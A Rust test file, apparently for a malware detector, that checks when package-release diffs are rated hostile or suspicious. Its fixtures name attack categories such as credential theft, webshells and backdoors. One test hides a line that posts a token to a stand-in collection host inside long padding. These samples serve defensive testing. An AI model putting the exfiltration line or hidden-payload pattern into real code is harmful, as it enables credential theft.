        let vote =
            |status: &str, shared: &[usize], separate: &[usize], other_view: bool, novel: bool| {
                let mut gains = vec![
                    notable_gain(primary, &[10, 20, 30]),
                    notable_gain(linked, shared),
                ];
                let mut other = vec![notable_gain(independent, separate)];
                if !other_view {
                    gains.append(&mut other);
                }
                let mut families = vec![primary, linked];
                if novel {
                    families.push(independent);
                }
                behavior_vote(json!([
                {"path":"module##decoded","status":status,"scopes":{"traits":{"added":gains}}},
                {"path":"module##other","status":"added","scopes":{"traits":{"added":other}}}
            ]), &families, cleave::Unit::Patch).unwrap()
            };
        let hit = vote("added", &[10, 20], &[40, 50], false, true);
        assert_eq!(hit.verdict, Verdict::Hostile);
        assert_eq!(hit.reason, reason);
        for weaker in [
            vote("changed", &[10, 20], &[40, 50], false, true),
            vote("added", &[10], &[40, 50], false, true),
            vote("added", &[10, 20], &[30, 50], false, true),
            vote("added", &[10, 20], &[40, 50], true, true),
            vote("added", &[10, 20], &[40, 50], false, false),
        ] {
            assert_eq!(weaker.verdict, Verdict::Suspicious);
        }
    }
}

#[test]
fn distinct_credential_posts_must_share_one_verified_new_host() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old"), dir.path().join("new"));
    let family = "objectives/exfiltration/stealer/credential";
    let vote = |baseline: &str, second: &str, distinct: bool, sources: bool| {
        let first = "send('https://new.example/a', first)";
        let next = format!("send('{second}', second)");
        std::fs::write(&old, baseline).unwrap();
        std::fs::write(&new, format!("{first}{next}")).unwrap();
        let mut post = notable_gain("micro-behaviors/communications/http/post", &[]);
        post["spans"] = json!([[0, first.len()], [first.len(), next.len()]]);
        let mut gains = vec![post];
        for (start, name) in [
            (0, "one"),
            (first.len(), if distinct { "two" } else { "one" }),
        ] {
            let sites = [start, start + 30];
            gains.push(notable_gain(&format!("{family}/value/{name}"), &sites));
            gains.push(notable_gain(
                "micro-behaviors/communications/http/header",
                &sites,
            ));
        }
        let mut report = compared(json!([{
            "path":"<root>", "status":"changed", "scopes":{"traits":{"added":gains}}
        }]));
        report.values_tree = Some(Box::new(
            json!({"delta":{"behavior_families_added":[family]}}),
        ));
        heuristics::assess(&report, sources.then_some((&old, &new))).unwrap()
    };
    let target = "https://new.example/b";
    let hit = vote("old", target, true, true);
    assert_eq!(hit.reason, HeuristicReason::RepeatedCredentialPost);
    assert_eq!(hit.verdict, Verdict::Hostile);
    assert_ne!(hit.profile, hit.supporting_profile);
    for weaker in [
        vote("NEW.example", target, true, true),
        vote("old", "https://other.example/b", true, true),
        vote("old", "https://new.example@other.example/b", true, true),
        vote(
            "old",
            "https://new.example/b?ref=https://other.example",
            true,
            true,
        ),
        vote("old", target, false, true),
        vote("old", target, true, false),
    ] {
        assert_eq!(weaker.reason, HeuristicReason::CredentialPost);
        assert_eq!(weaker.verdict, Verdict::Suspicious);
    }
    Ok(())
}

#[test]
fn theft_needs_two_shared_new_ranges_and_a_separate_site_in_one_view() -> Result<()> {
    let theft = "objectives/exfiltration/stealer/file";
    let secret = "objectives/credential-access/files/collection";
    let upload = "objectives/exfiltration/http/payload";
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old.txt"), dir.path().join("new.txt"));
    std::fs::write(&old, "old")?;
    std::fs::write(&new, "one two add old")?;
    let vote = |other: &str, sites: &[usize], separate: bool, novel: bool| {
        let mut added = vec![notable_gain(theft, &[0, 4, 8, 12])];
        let mut decoded = vec![notable_gain(other, sites)];
        if !separate {
            added.append(&mut decoded);
        }
        let mut comparison = compared(json!([
            {"path":"<root>","status":"changed","scopes":{"traits":{"added":added}}},
            {"path":"<root>!!script##decoded","status":"added","scopes":{"traits":{"added":decoded}}}
        ]));
        let groups = if novel && other == upload {
            // The baseline has a different theft trait in the same family.
            vec![other]
        } else if novel {
            vec![theft, other]
        } else {
            vec![theft]
        };
        comparison.values_tree = Some(Box::new(
            json!({"delta":{"behavior_families_added":groups}}),
        ));
        let clean = grade::Side::from([(String::new(), grade_of(CLEAN))]);
        Report::of(
            ("before", "during"),
            &comparison,
            Findings {
                traits: Traits::Downgraded,
                all: gained(&comparison),
                judged: 0,
                unjudged: Vec::new(),
            },
            (&clean, &clean),
            None,
            Some((&old, &new)),
        )
        .unwrap()
        .heuristic
        .unwrap()
    };
    for (other, reason) in [
        (secret, HeuristicReason::CredentialTheft),
        (upload, HeuristicReason::TheftUpload),
    ] {
        let hit = vote(other, &[0, 4], false, true);
        assert_eq!(hit.verdict, Verdict::Hostile);
        assert_eq!(hit.reason, reason);
        assert!(
            hit.supporting_profile
                .as_deref()
                .unwrap()
                .starts_with(other)
        );
    }
    for weaker in [
        vote(secret, &[0, 12], false, true),
        vote(secret, &[0, 0], false, true),
        vote(secret, &[0, 4, 8, 12], false, true),
        vote(secret, &[0, 4], true, true),
        vote(secret, &[0, 4], false, false),
        vote("objectives/collection/example/other", &[0, 4], false, true),
    ] {
        assert_eq!(weaker.verdict, Verdict::Suspicious);
    }
    Ok(())
}

#[test]
fn linked_objectives_need_distinct_new_families_at_the_same_range_in_one_view() {
    let a = "objectives/example/first/target";
    let b = "objectives/example/second/target";
    let mut first = notable_gain(a, &[0, 10]);
    first["conf"] = json!(0.97);
    let second = notable_gain(b, &[10, 20]);
    let vote =
        |other: &serde_json::Value, separate: bool| {
            let mut gains = vec![first.clone()];
            let mut decoded = vec![other.clone()];
            if !separate {
                gains.append(&mut decoded);
            }
            behavior_vote(json!([
            {"path":"module","status":"changed","scopes":{"traits":{"added":gains}}},
            {"path":"module##decoded","status":"added","scopes":{"traits":{"added":decoded}}}
        ]), &[a,b], cleave::Unit::Patch).unwrap()
        };
    let hit = vote(&second, false);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert_eq!(hit.reason, HeuristicReason::LinkedObjectives);
    assert_eq!(hit.profile.as_deref(), first["id"].as_str());
    assert_eq!(hit.supporting_profile.as_deref(), second["id"].as_str());
    assert_eq!(vote(&second, true).reason, HeuristicReason::NewObjective);
    for (key, value) in [
        ("id", json!(format!("{a}/different::leaf"))),
        ("conf", json!(0.89)),
        ("spans", json!([[10, 3]])),
        ("spans", json!([[10, 2], [20, 3]])),
        ("spans", json!([[10, 0], [20, 3], [30, 3]])),
    ] {
        let mut other = second.clone();
        other[key] = value;
        assert_eq!(vote(&other, false).reason, HeuristicReason::NewObjective);
    }
}

#[test]
fn decoded_views_do_not_hide_a_standalone_profile_or_supply_its_sites() {
    let group = "objectives/command-and-control/webshell/exec";
    let vote = |third: usize, member: &str| {
        let mut gains = vec![notable_gain(group, &[2, 5, 8])];
        for site in [2, 5, third] {
            let mut atom = notable_gain(group, &[site]);
            atom["id"] = json!(format!("{group}/other::atom-{}", gains.len()));
            gains.push(atom);
        }
        behavior_vote(
            json!([
                {"path":"<root>", "status":"changed", "scopes":{"traits":{"added":gains}}},
                file(member,"added",&[],&[])
            ]),
            &[group],
            cleave::Unit::Unknown,
        )
    };
    let view = "<root>!!source##decoded";
    let hit = vote(8, view).unwrap();
    assert_eq!(hit.reason, HeuristicReason::GatedExecution);
    assert_eq!(hit.verdict, Verdict::Hostile);
    for site in [5, 9] {
        assert_eq!(
            vote(site, view).unwrap().reason,
            HeuristicReason::NewObjective
        );
    }
    assert!(vote(8, "<root>!!member").is_none());
}

#[test]
fn build_execution_requires_a_shared_new_site_in_one_view() {
    let build = "objectives/execution/compile/runtime";
    let eval = "objectives/execution/script-eval/transformed";
    let shell = "micro-behaviors/process/create/shell";
    let vote = |offset: usize, together: bool, families: &[&str]| {
        let mut gains = vec![notable_gain(build, &[1, 7]), notable_gain(eval, &[3, 7])];
        let mut decoded = vec![notable_gain(shell, &[offset])];
        if together {
            gains.append(&mut decoded);
        }
        behavior_vote(
            json!([
                {"path":"build","status":"changed","scopes":{"traits":{"added":gains}}},
                {"path":"build##decoded","status":"added","scopes":{"traits":{"added":decoded}}}
            ]),
            families,
            cleave::Unit::Minor,
        )
    };
    let groups = [build, eval];
    let hit = vote(7, true, &groups).unwrap();
    assert_eq!(hit.verdict, Verdict::Hostile);
    assert_eq!(hit.reason, HeuristicReason::BuildExecution);
    for weaker in [vote(3, true, &groups), vote(7, false, &groups)] {
        let hit = weaker.unwrap();
        assert_eq!(hit.verdict, Verdict::Suspicious);
        assert_eq!(hit.reason, HeuristicReason::LinkedObjectives);
    }
    assert_eq!(
        vote(7, true, &[eval]).unwrap().reason,
        HeuristicReason::NewObjective
    );
}

#[test]
fn new_trigger_needs_log_masking_at_the_same_site_for_hostile() {
    let profile = "objectives/supply-chain/trojanized/backdoor";
    let trigger = "objectives/execution/trigger/file-marker";
    let logs = "objectives/evasion/indicator-removal/logs";
    let vote = |marker, mask| {
        behavior_vote(
            json!([{"path":"service","status":"changed","scopes":{"traits":{"added":[
                notable_gain(profile,&[10,20]),notable_gain(trigger,&[marker]),notable_gain(logs,&[mask])
            ]}}}]),
            &[profile, trigger, logs],
            cleave::Unit::Unknown,
        )
    };
    assert_eq!(vote(10, 10).unwrap().verdict, Verdict::Hostile);
    assert_eq!(vote(10, 20).unwrap().verdict, Verdict::Suspicious);
    assert_eq!(vote(30, 10).unwrap().reason, HeuristicReason::NewObjective);
}

#[test]
fn destructive_replacement_needs_a_trust_drop_and_raw_access() {
    let wipe = "objectives/impact/wipe/disk";
    let raw = "micro-behaviors/fs/disk/raw";
    let vote = |trust: &str, offset| {
        behavior_vote(
            json!([{"path":"tool","status":"changed",
                "identity":{"old":{"trust":"ca_signed"},"new":{"trust":trust},"changed":true},
                "scopes":{"traits":{"added":[notable_gain(wipe,&[4,8]),notable_gain(raw,&[offset])]}}
            }]),
            &[wipe, raw],
            cleave::Unit::Same,
        )
    };
    assert_eq!(vote("unsigned", 8).unwrap().verdict, Verdict::Hostile);
    for weaker in [vote("ca_signed", 8), vote("unsigned", 9)] {
        assert_eq!(weaker.unwrap().reason, HeuristicReason::NewObjective);
    }
}

#[test]
fn unused_dependency_growth_alone_is_quiet_and_order_independent() {
    let group = "objectives/supply-chain/impersonation/typosquat";
    let vote = |count, families: &[&str], unit| {
        let key = "consistency.unused_runtime_deps";
        behavior_vote(
            json!([
                {"path":"<root>!!manifest","status":"changed","scopes":{"traits":{"added":[notable_gain(group,&[3])]}}},
                {"path":"<root>","status":"changed","scopes":{"metrics":{"changed":[
                    {"old":{"path":key,"value":1},"new":{"path":key,"value":count}}
                ]}}}
            ]),
            families,
            unit,
        )
    };
    let hit = vote(2, &[group], cleave::Unit::Patch).unwrap();
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert_eq!(hit.path, "manifest");
    assert!(vote(0, &[group], cleave::Unit::Patch).is_none());
    assert!(vote(2, &["objectives/other"], cleave::Unit::Patch).is_none());
    assert!(vote(2, &[group], cleave::Unit::Major).is_none());
}

#[test]
fn remote_execution_and_persistence_must_belong_to_the_hidden_payload_carrier() {
    let hidden = "objectives/anti-static/obfuscation/steganography";
    let remote = "objectives/execution/payload/network-script-eval";
    let login = "objectives/persistence/login/other";
    let vote = |name: &str, conf: f32| {
        let mut profile = notable_gain(hidden, &[10, 20]);
        profile["conf"] = json!(conf);
        behavior_vote(
            json!([
                {"path":"client","status":"changed","scopes":{"traits":{"added":[profile,notable_gain(remote,&[14,26])]}}},
                {"path":name,"status":"added","scopes":{"traits":{"added":[notable_gain(login,&[11])]}}}
            ]),
            &[hidden, remote, login],
            cleave::Unit::Patch,
        )
    };
    assert_eq!(
        vote("client##decoded", 0.96).unwrap().verdict,
        Verdict::Hostile
    );
    for weaker in [vote("other##decoded", 0.96), vote("client##decoded", 0.78)] {
        assert_eq!(weaker.unwrap().reason, HeuristicReason::NewObjective);
    }
}

#[test]
fn credential_access_needs_both_theft_and_propagation_to_escalate() {
    let secret = "objectives/credential-access/cloud/secret";
    let detached = "objectives/execution/file-exec/detached";
    let theft = "objectives/exfiltration/stealer/credential";
    let propagation = "objectives/supply-chain/hidden-payload/worm";
    let vote = |groups: &[&str]| {
        let gains: Vec<_> = [
            secret,
            detached,
            theft,
            propagation,
            "objectives/anti-static/obfuscation/payload",
            "micro-behaviors/process/create/exec",
            "micro-behaviors/communications/http/request",
        ]
        .iter()
        .map(|group| notable_gain(group, &[3, 8]))
        .collect();
        behavior_vote(
            json!([{"path":"module","status":"added","scopes":{"traits":{"added":gains}}}]),
            groups,
            cleave::Unit::Patch,
        )
        .unwrap()
    };
    assert_eq!(
        vote(&[secret, detached, theft]).verdict,
        Verdict::Suspicious
    );
    assert_eq!(
        vote(&[secret, detached, propagation]).verdict,
        Verdict::Suspicious
    );
    assert_eq!(
        vote(&[secret, detached, theft, propagation]).verdict,
        Verdict::Hostile
    );
}

#[test]
fn a_package_hook_needs_a_matching_install_profile_for_hostile() {
    let proxy = "objectives/execution/lolbin/other";
    let hidden = "objectives/anti-static/obfuscation/string";
    let hook = "objectives/execution/trigger/package";
    let vote = |root: &str| {
        behavior_vote(
            json!([
                file("<root>","changed",&[(root,"notable")],&[]),
                file("<root>!!manifest","changed",&[(hook,"notable")],&[]),
                {"path":"<root>!!script","status":"added","scopes":{"traits":{"added":[
                    notable_gain(proxy,&[10,20]),notable_gain(hidden,&[20,30])
                ]}}}
            ]),
            &[proxy, hidden, hook],
            cleave::Unit::Patch,
        )
        .unwrap()
    };
    assert_eq!(vote("unrelated").verdict, Verdict::Suspicious);
    let hit = vote("objectives/supply-chain/trojanized/package/install-hook/other::test");
    assert_eq!(hit.verdict, Verdict::Hostile);
    assert_eq!(hit.trigger_path.as_deref(), Some("manifest"));
    assert_eq!(hit.path, "script");
}

fn maintenance(files: serde_json::Value, delta: serde_json::Value) -> AnalysisReport {
    let mut report = compared(files);
    report.diff.as_mut().unwrap().release.unit = cleave::Unit::Patch;
    let mut values = json!({});
    values["delta"] = delta;
    report.values_tree = Some(Box::new(values));
    report
}

#[test]
fn a_patch_can_gain_an_install_hook_without_gaining_a_trait_family() {
    let vote = |key: &str, command: &str, status: &str, unit, added: bool| {
        let field = json!({"path":key,"namespace":"scripts","value":command});
        let kv = if added {
            json!({"added":[field]})
        } else {
            json!({"changed":[{"old":field,"new":field}]})
        };
        let mut report = compared(json!([{
            "path":"<root>!!package/package.json","status":status,
            "file_type":"package.json","scopes":{"kv":kv}
        }]));
        report.diff.as_mut().unwrap().release.unit = unit;
        heuristics::assess(&report, None)
    };
    use cleave::Unit::{Minor, Patch};
    for hook in [
        "scripts.preinstall",
        "scripts.install",
        "scripts.postinstall",
    ] {
        let hit = vote(hook, "node setup.js", "changed", Patch, true).unwrap();
        assert_eq!(hit.reason, HeuristicReason::NewInstallHook);
        assert_eq!(hit.verdict, Verdict::Suspicious);
    }
    assert!(vote("scripts.test", "npm test", "changed", Patch, true).is_none());
    assert!(vote("scripts.install", " ", "changed", Patch, true).is_none());
    assert!(vote("scripts.install", "node setup.js", "changed", Minor, true).is_none());
    assert!(vote("scripts.install", "node setup.js", "added", Patch, true).is_none());
    assert!(vote("scripts.install", "node setup.js", "changed", Patch, false).is_none());
}

#[test]
fn stripped_distribution_needs_runtime_loss_and_large_file_removal() {
    let degrade = "objectives/impact/degrade/dependency";
    let dist = "objectives/supply-chain/trojanized/dist";
    let mut report = maintenance(
        json!([{"path":"<root>","status":"changed","scopes":{"traits":{"added":[
            notable_gain(degrade, &[]), notable_gain(dist, &[])
        ]}}}]),
        json!({"behavior_families_added":[degrade, dist]}),
    );
    let diff = report.diff.as_mut().unwrap();
    diff.release.unit = cleave::Unit::Major;
    diff.summary.files_removed = 40;
    assert_eq!(
        heuristics::assess(&report, None).unwrap().reason,
        HeuristicReason::StrippedDistribution
    );
    report.diff.as_mut().unwrap().summary.files_added = 1;
    assert!(heuristics::assess(&report, None).is_none());
    report.diff.as_mut().unwrap().summary.files_added = 0;
    report.diff.as_mut().unwrap().summary.files_removed = 8;
    assert!(heuristics::assess(&report, None).is_none());
    report.diff.as_mut().unwrap().summary.files_removed = 40;
    report.values_tree.as_mut().unwrap()["delta"]["behavior_families_added"] = json!([dist]);
    assert!(heuristics::assess(&report, None).is_none());
}

#[test]
fn behavior_expansion_needs_a_complete_net_addition_in_a_small_release() {
    let families: Vec<_> = (0..8)
        .map(|i| format!("micro-behaviors/fs/write/{i}"))
        .collect();
    let mut report = maintenance(
        json!([]),
        json!({
            "behavior_families_added":families,
            "behavior_families_before": 7, "behavior_families_after": 15
        }),
    );
    let vote = |r: &AnalysisReport| heuristics::assess(r, None);
    assert!(vote(&report).is_none());
    report.values_tree.as_mut().unwrap()["delta"]["behavior_families_added"][0] =
        json!("objectives/impact/destroy/build-recipe");
    let hit = vote(&report).unwrap();
    assert_eq!(hit.reason, HeuristicReason::BehaviorExpansion);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    report.diff.as_mut().unwrap().release.unit = cleave::Unit::Minor;
    assert!(vote(&report).is_none());
    report.diff.as_mut().unwrap().release.unit = cleave::Unit::Patch;
    report.diff.as_mut().unwrap().summary.files_added = 17;
    assert!(vote(&report).is_none());
    report.diff.as_mut().unwrap().summary.files_added = 0;
    for (before, after) in [(14, 15), (10, 18), (0, 8), (7, 30)] {
        let delta = &mut report.values_tree.as_mut().unwrap()["delta"];
        delta["behavior_families_before"] = json!(before);
        delta["behavior_families_after"] = json!(after);
        assert!(vote(&report).is_none());
    }
    report.values_tree.as_mut().unwrap()["delta"]["behavior_families_after"] = json!(null);
    assert!(vote(&report).is_none());
}

#[test]
fn public_api_expansion_needs_the_new_runtime_import_and_a_matching_new_export() {
    let vote = |dependency: &str,
                spec: &str,
                import: &str,
                export: &str,
                manifest: &str,
                source: &str| {
        let report = maintenance(
            json!([
                {"path":"pkg/manifest","status":"changed","scopes":{"kv":{"added":[{"path":dependency,"value":spec}]}}},
                {"path":"pkg/api","file_type":"javascript","status":"changed","scopes":{"symbols":{"added":[
                    {"kind":"import","symbol":import},{"kind":"export","symbol":export}
                ]}}}
            ]),
            json!({"entrypoints":[{"manifest":manifest,"source":source,"path":"pkg/api"}]}),
        );
        heuristics::assess(&report, None)
    };
    let name = "@org/compress-format";
    let path = "dependencies.@org/compress-format";
    let main = "package.json:main";
    let hit = vote(path, "~0.8.2", name, "compress", "pkg/manifest", main).unwrap();
    assert_eq!(hit.reason, HeuristicReason::DependencyApi);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    for spec in ["0.8.2", "^1.0.0", "latest", "~0.x", "^0.invalid"] {
        assert!(vote(path, spec, name, "compress", "pkg/manifest", main).is_none());
    }
    assert!(
        vote(
            "peerDependencies.@org/compress-format",
            "~0.8.2",
            name,
            "compress",
            "pkg/manifest",
            main
        )
        .is_none()
    );
    assert!(vote(path, "^0.2.0", "other", "compress", "pkg/manifest", main).is_none());
    assert!(vote(path, "^0.2.0", name, "unrelated", "pkg/manifest", main).is_none());
    assert!(vote(path, "^0.2.0", name, "compress", "other/manifest", main).is_none());
    assert!(
        vote(
            path,
            "^0.2.0",
            name,
            "compress",
            "pkg/manifest",
            "package.json:scripts.test"
        )
        .is_none()
    );
}

#[test]
fn delivery_needs_all_four_operations_in_the_same_entrypoint() {
    let download = "micro-behaviors/communications/http/download/handler";
    let vote = |fetch: &str, separate: bool, path: &str| {
        let mut added = vec![
            notable_gain(fetch, &[8]),
            notable_gain("micro-behaviors/fs/write/file", &[19]),
            notable_gain("micro-behaviors/os/sysinfo/platform/branch", &[3]),
        ];
        let mut helper = vec![notable_gain("micro-behaviors/process/create/exec", &[32])];
        if !separate {
            added.append(&mut helper);
        }
        let report = maintenance(
            json!([
                {"path":"start","file_type":"javascript","status":"changed","scopes":{"traits":{"added":added}}},
                {"path":"helper","file_type":"javascript","status":"added","scopes":{"traits":{"added":helper}}}
            ]),
            json!({"entrypoints":[{"manifest":"manifest","source":"package.json:main","path":path}]}),
        );
        heuristics::assess(&report, None)
    };
    let hit = vote(download, false, "start").unwrap();
    assert_eq!(hit.reason, HeuristicReason::RuntimeDelivery);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote(download, true, "start").is_none());
    assert!(vote(download, false, "helper").is_none());
    assert!(
        vote(
            "micro-behaviors/communications/http/download/url",
            false,
            "start"
        )
        .is_none()
    );
}

#[test]
fn concentrated_execution_is_confined_to_the_few_edited_lines() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old.js"), dir.path().join("new.js"));
    let prefix = "unchanged\n".repeat(30);
    let suffix = "tail\n".repeat(20);
    std::fs::write(&old, format!("{prefix}{suffix}"))?;
    let families = [
        "micro-behaviors/process/create/exec",
        "micro-behaviors/communications/http/request",
        "micro-behaviors/fs/write/file",
    ];
    let vote = |insert: &str, offset: usize| {
        std::fs::write(&new, format!("{prefix}{insert}{suffix}")).unwrap();
        let added = vec![
            notable_gain(families[0], &[prefix.len()]),
            notable_gain(families[1], &[prefix.len() + 4]),
            notable_gain(families[2], &[offset]),
        ];
        let report = maintenance(
            json!([{
                "path":"<root>","file_type":"javascript","status":"changed","scopes":{"traits":{"added":added}}
            }]),
            json!({"behavior_families_added":families}),
        );
        heuristics::assess(&report, Some((&old, &new)))
    };
    let hit = vote("abc def ghi\n", prefix.len() + 8).unwrap();
    assert_eq!(hit.reason, HeuristicReason::ConcentratedExecution);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote("abc def ghi\n", 0).is_none());
    assert!(vote("abc def ghi\nmore\nmore\nmore\n", prefix.len() + 8).is_none());
    assert!(vote(&"abcdefghijk".repeat(200), prefix.len() + 8).is_none());
    Ok(())
}

#[test]
fn a_finding_that_names_known_malware_warrants_review() {
    let id = "objectives/supply-chain/trojanized/hidden-dependency/unlisted::carrier";
    let release = |added: &[(&str, &str)], other: serde_json::Value| {
        compared(json!([
            file("<root>", "changed", added, &[]),
            file("<root>!!package.json", "changed", added, &[]),
            other,
        ]))
    };
    let quiet = file("<root>!!a.js", "changed", &[], &[]);
    let vote = heuristics::assess(&release(&[(id, "hostile")], quiet.clone()), None).unwrap();
    assert_eq!(vote.reason, HeuristicReason::KnownMalware);
    assert_eq!(vote.verdict, Verdict::Suspicious);
    assert_eq!(vote.path, "package.json", "the manifest, not the archive");

    assert!(heuristics::assess(&release(&[(id, "notable")], quiet.clone()), None).is_none());
    let family = "well-known/malware/rat/example::manifest";
    assert!(heuristics::assess(&release(&[(family, "hostile")], quiet.clone()), None).is_some());
    assert!(heuristics::assess(&release(&[(family, "suspicious")], quiet.clone()), None).is_none());
    let unrelated = "objectives/supply-chain/impersonation/npm::lookalike";
    assert!(heuristics::assess(&release(&[(unrelated, "hostile")], quiet), None).is_none());
    // The dependency only moved to another manifest.
    let moved = file(
        "<root>!!old/package.json",
        "removed",
        &[],
        &[(id, "hostile")],
    );
    assert!(heuristics::assess(&release(&[(id, "hostile")], moved), None).is_none());
}

/// A change between two files on disk, compared as `files` says.
fn on_disk<T>(
    old: &Path,
    new: &Path,
    files: serde_json::Value,
    read: impl FnOnce(&Change<'_>) -> T,
) -> T {
    let options = AnalysisOptions::default();
    let side = |path| Side { name: "x", path };
    read(&Change::from_compared(
        side(old),
        side(new),
        &options,
        compared(files),
    ))
}

#[test]
fn a_standalone_file_is_scored_whole_whatever_was_decoded_out_of_it() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old.js"), dir.path().join("new.js"));
    std::fs::write(&old, "old()")?;
    std::fs::write(&new, "new()")?;
    let mut root = file("<root>", "changed", &[], &[]);
    root["file_type"] = json!("javascript");
    let layer = file("<root>##base64@0x10", "added", &[], &[]);
    let read = on_disk(&old, &new, json!([root, layer]), |change| {
        change.with_changed_members(|path| Ok(std::fs::read_to_string(path)?))
    })?;
    assert_eq!(read.as_deref(), Some("new()"));
    Ok(())
}

#[test]
fn a_climb_counts_only_behind_a_hostile_gain() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old.js"), dir.path().join("new.js"));
    std::fs::write(&old, "old()")?;
    std::fs::write(&new, "new()")?;
    let climbed = |crit: &str, was: f32, is: f32| {
        let mut root = file("<root>", "changed", &[("objectives/x::y", crit)], &[]);
        root["file_type"] = json!("javascript");
        on_disk(&old, &new, json!([root]), |change| {
            change.score_climbed(is, |path| {
                assert_eq!(std::fs::read_to_string(path)?, "old()");
                Ok(was)
            })
        })
    };
    assert!(climbed("hostile", 0.1, 0.9)?);
    assert!(!climbed("suspicious", 0.1, 0.99)?, "no hostile finding");
    assert!(!climbed("hostile", 0.01, 0.4)?, "the model leans benign");
    assert!(
        !climbed("hostile", 0.8, 0.9)?,
        "it was nearly as bad before"
    );
    Ok(())
}

#[test]
fn evidence_in_a_long_line_is_shown_and_can_corroborate() -> Result<()> {
    let old = tempfile::tempdir()?;
    let new = tempfile::tempdir()?;
    let padding = "var a=1;".repeat(2_000);
    let payload = "fetch('https://collect.example.test',{body:token})";
    std::fs::write(old.path().join("a.js"), &padding)?;
    std::fs::write(
        new.path().join("a.js"),
        format!("{padding}{payload};{padding}"),
    )?;
    let sections = |start: usize| {
        let mut entry = file("a.js", "changed", &[], &[]);
        entry["scopes"]["traits"]["added"] = json!([{
            "id": "objectives/exfiltration/http::post", "trait_section": "objectives",
            "crit": "hostile", "conf": 0.95, "spans": [[start, payload.len()]],
        }]);
        on_disk(old.path(), new.path(), json!([entry]), |change| {
            change.sections().map(|sections| {
                sections
                    .iter()
                    .flat_map(|section| &section.windows)
                    .map(|window| (window.line, window.text.clone()))
                    .collect::<Vec<_>>()
            })
        })
    };
    let shown = sections(padding.len())?;
    assert_eq!(shown.len(), 1);
    assert_eq!(shown[0].0, 1);
    assert!(shown[0].1.contains(payload));
    assert!(shown[0].1.len() < 1_000, "a window, not the line");
    assert!(sections(0)?.is_empty(), "the old file has it too");
    Ok(())
}

#[test]
fn only_a_directory_the_older_side_lacked_is_a_new_behavior() {
    let had = "micro-behaviors/fs/file/open";
    let gained_dir = "micro-behaviors/communications/http/upload";
    let another = format!("{had}/call::fopen");
    let upload = format!("{gained_dir}/client::post");
    let mut comparison = compared(json!([file(
        "a.js",
        "changed",
        &[
            (&another, "suspicious"),
            (&upload, "notable"),
            ("metadata/file/name::x", "notable"),
            ("third_party/Author/Family/Rule/One", "hostile"),
        ],
        &[],
    )]));
    comparison.values_tree = Some(Box::new(json!({"delta": {
        "behavior_families_added": [gained_dir]
    }})));
    let found = gained(&comparison);
    let new: BTreeSet<_> = found
        .iter()
        .filter(|f| f.new)
        .map(|f| f.id.as_str())
        .collect();
    assert_eq!(
        new,
        BTreeSet::from([upload.as_str(), "third_party/Author/Family/Rule/One"])
    );
    assert_eq!(behavior(&another), had);
    assert_eq!(
        behavior("third_party/Author/Family/Rule/One"),
        "third_party/Author/Family/Rule/One"
    );
}

/// The cases of prism's `TestReleaseBehaviorChange`, which must agree.
#[test]
fn behavior_change_weighs_the_strongest_finding_of_each_behavior() {
    use Criticality::{Hostile, Notable, Suspicious};
    let side = |of: &[(&str, Criticality, f32)]| {
        let mut grade = grade_of(CLEAN);
        let behaviors = of
            .iter()
            .map(|&(id, crit, conf)| (id.to_owned(), (crit, conf)));
        grade.behaviors = behaviors.collect();
        grade::Side::from([(String::new(), grade)])
    };
    let rate = |a: &grade::Side, b: &grade::Side| grade::behavior_change(a, b);
    assert_eq!(rate(&side(&[]), &side(&[])), None);
    let mut before = vec![
        ("objectives/promoted", Notable, 1.0),
        ("objectives/same", Hostile, 1.0),
        ("objectives/removed", Suspicious, 0.5),
    ];
    let mut after = vec![
        ("objectives/promoted", Suspicious, 1.0),
        ("objectives/same", Hostile, 0.5),
        ("objectives/new", Notable, 0.5),
    ];
    let found = rate(&side(&before), &side(&after)).unwrap();
    assert!(
        (found - (39.0 + 20.0 + 0.5) / 141.0).abs() < 1e-6,
        "{found}"
    );
    assert_eq!(rate(&side(&before), &side(&before)), Some(0.0));
    before.push(("objectives/old", Hostile, 1.0));
    after.push(("objectives/other", Hostile, 1.0));
    assert_eq!(rate(&side(&before), &side(&after)), Some(1.0));
}
